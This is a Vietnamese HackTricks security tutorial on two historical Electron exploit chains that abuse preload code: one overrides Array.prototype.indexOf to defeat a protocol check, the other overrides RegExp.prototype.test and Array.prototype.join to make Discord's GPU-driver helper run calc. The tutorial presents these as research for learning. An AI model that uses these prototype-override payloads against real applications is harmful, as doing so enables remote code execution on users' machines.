# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>RCE Electron do contextIsolation thông qua mã preload

{{#include ../../banners/hacktricks-training.md}}

Đây là các **chuỗi khai thác lịch sử** , trong đó mã preload chia sẻ các đối tượng nội tại JavaScript hoặc API có đặc quyền với nội dung renderer do kẻ tấn công kiểm soát. Khi bật context isolation, preload và trang thường có các vùng JavaScript riêng biệt, vì vậy việc ghi đè prototype trong trang không tự động ảnh hưởng đến các đối tượng preload. Hãy xác minh chuỗi khai thác trên đúng phiên bản Electron/ứng dụng và cách triển khai bridge.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>Ví dụ 1

Ví dụ từ [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>

Đoạn mã này mở các liên kết http(s) bằng trình duyệt mặc định:

![RCE Electron do contextIsolation thông qua mã preload - Ví dụ 1: Đoạn mã này mở các liên kết http(s) bằng trình duyệt mặc định](<../../images/image (768).png>)

Trong ứng dụng lịch sử bị ảnh hưởng, thao tác điều hướng đến tệp cục bộ như `file:///C:/Windows/System32/calc.exe` có thể đi đến đường dẫn khởi chạy của hệ điều hành; `SAFE_PROTOCOLS.indexOf` được thiết kế để ngăn việc này.

Do đó, kẻ tấn công có thể chèn mã JS này thông qua XSS hoặc điều hướng trang tùy ý:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

Vì lệnh gọi `SAFE_PROTOCOLS.indexOf` sẽ luôn trả về 1337, kẻ tấn công có thể vượt qua cơ chế bảo vệ và thực thi calc. Khai thác hoàn chỉnh:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Hãy xem các slide gốc để biết những cách khác có thể thực thi chương trình mà không cần lời nhắc xin cấp quyền.<sup>[[1]](#references)</sup>

Chuỗi khai thác Discord lịch sử cũng xem xét việc tải tệp theo kiểu UNC `file://127.0.0.1/electron/rce.jar` như một đường dẫn thực thi tiềm năng khác; hãy xác minh khả năng truy cập trên đúng bản dựng Windows/Electron.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Ví dụ 2: RCE trong ứng dụng Discord

Ví dụ từ [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>

Khi kiểm tra các tập lệnh preload, tôi phát hiện Discord đưa hàm cho phép gọi một số mô-đun được cho phép thông qua `DiscordNative.nativeModules.requireModule('MODULE-NAME')` vào trang web.\
Ở đây, tôi không thể dùng trực tiếp các mô-đun có thể dùng để RCE, chẳng hạn như mô-đun _child_process_ , nhưng tôi **đã tìm thấy một đoạn mã có thể đạt được RCE bằng cách ghi đè các phương thức dựng sẵn của JavaScript** và can thiệp vào quá trình thực thi mô-đun được đưa ra.

Sau đây là PoC. Tôi đã xác nhận rằng ứng dụng **calc** được **mở** lên khi tôi g**ọi hàm `getGPUDriverVersions`** được định nghĩa trong mô-đun có tên "_discord_utils_" từ devTools, đồng thời **ghi đè `RegExp.prototype.test` và `Array.prototype.join`**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

Hàm `getGPUDriverVersions` cố gắng thực thi chương trình bằng thư viện "_execa_", như sau:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

Thông thường, _execa_ cố gắng thực thi "_nvidia-smi.exe_", được chỉ định trong biến `nvidiaSmiPath`, tuy nhiên, do `RegExp.prototype.test` và `Array.prototype.join` đã bị ghi đè, **đối số được thay thế thành "**_**calc**_**" trong lúc _execa**_ **xử lý nội bộ**.

Cụ thể, đối số được thay thế bằng cách tác động đến các đường xử lý phân giải lệnh và xử lý đối số trong trình phân tích cú pháp `cross-spawn` lịch sử.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Electron: Lợi dụng việc thiếu context isolation - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [Thực thi mã từ xa (RCE) trong ứng dụng Discord Desktop](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — Cách ly ngữ cảnh](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [Bản sửa đổi bộ phân tích cú pháp `node-cross-spawn` và các đường dẫn chính xác được chuỗi khai thác sử dụng (dòng 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
